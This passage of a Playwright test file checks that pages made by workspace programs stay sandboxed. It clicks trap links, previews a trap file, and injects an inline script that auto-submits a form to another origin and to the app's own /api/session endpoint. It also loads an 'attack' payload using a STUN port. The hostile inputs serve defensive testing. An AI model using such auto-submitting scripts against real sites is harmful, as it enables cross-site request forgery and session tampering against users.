    await step("click link elsewhere", () => inTrap("login").getByRole("link", { name: "Link" }).click({ timeout: 5000 }));
    await step("hover Send", () => inTrap("trap").getByRole("button", { name: "Send" }).hover({ timeout: 5000 }));
    await step("click Send", () => inTrap("trap").getByRole("button", { name: "Send" }).click({ timeout: 5000 }));
    await step("click Other", () => inTrap("bare").getByRole("button", { name: "Other" }).click({ timeout: 5000 }));
    // The same in a preview of a file.
    await put("look/index.html", trap(origin));
    const file = await open("look/index.html", origin);
    await step("file", () => show(page, file, "file", "allow-scripts"), 2800);
    await step("file: hover link", () => page.frameLocator("#file").getByRole("link", { name: "Link" }).hover({ timeout: 5000 }));
    await step("file: click link", () => page.frameLocator("#file").getByRole("link", { name: "Link" }).click({ timeout: 5000 }));
    await step("file: click Send", () => page.frameLocator("#file").getByRole("button", { name: "Send" }).click({ timeout: 5000 }));
    // A page that submits a form by itself.
    page.on("console", (message) => console.log("LOOK console", message.text().slice(0, 300)));
    for (const action of [`${other}/form`, `${origin}/api/session`]) {
      say(origin, `<!doctype html><p>before</p><script>const form = document.createElement("form"); form.action = "${action}"; form.method = "post"; form.target = "_self"; document.body.append(form); form.submit();</script>`);
      const id = `self-${action.startsWith(other) ? "other" : "own"}`;
      await step(id, () => show(page, address, id, "allow-scripts allow-forms"));
      console.log("LOOK", browserName, id, page.frames().at(-1)?.url(), (await page.frameLocator(`#${id}`).locator("body").innerText({ timeout: 2000 }).catch(() => "no body")).slice(0, 200));
    }
    say(origin, attack(origin, `${origin}/x`, true, { a: "b" }, "null;").replaceAll("STUN", String(stun.address().port)));
    await step("attack", () => show(page, address, "attack", "allow-scripts allow-forms"), 1000);
    console.log("LOOK", browserName, "attack", page.frames().map((each) => each.url()).slice(-3).join(" "), (await page.frameLocator("#attack").locator("body").innerText({ timeout: 2000 }).catch(() => "no body")).slice(0, 200));
  });

  for (const host of ["localhost", "nas.local"]) test(`that is opened by itself shows nothing as if it were a page, at ${host}`, async ({ page, browserName, context }) => {
    test.setTimeout(120_000);
    test.skip(host !== "localhost" && browserName !== "chromium", "only Chromium can be told where a made-up name leads");
    const origin = `http://${nameFor(host, browserName)}:${server.port}`;
    await signIn(page, origin);
    const address = await openProgram(ada, mine, origin);
    say(origin, trap(origin));
    const before = await context.cookies();
    for (const name of ["", ...traps]) {
      // One that is given as a file, or stopped by our script, never says that it is loaded.
      await page.goto(address + name, { waitUntil: "commit", timeout: 10_000 }).catch(() => undefined);
      await page.waitForTimeout(name === "" ? 3500 : 700);
      const text = await page.locator("body").innerText({ timeout: 2000 }).catch(() => "");
      if (text.includes("trap page")) expect(text.trim(), name).toMatch(/^(?:This page is made by a program in the workspace\. Never type a password here\.|\ufeff?<!doctype)/);
      if (browserName === "chromium" && shownTraps.includes(name)) expect(text.trim(), name).toBe("Open this from the workspace.");
      expect(page.url().startsWith("http") ? new URL(page.url()).origin : origin, name).toBe(origin);
    }
    expect(await context.cookies()).toEqual(before);
    expect(reached).toEqual([]);
  });
});
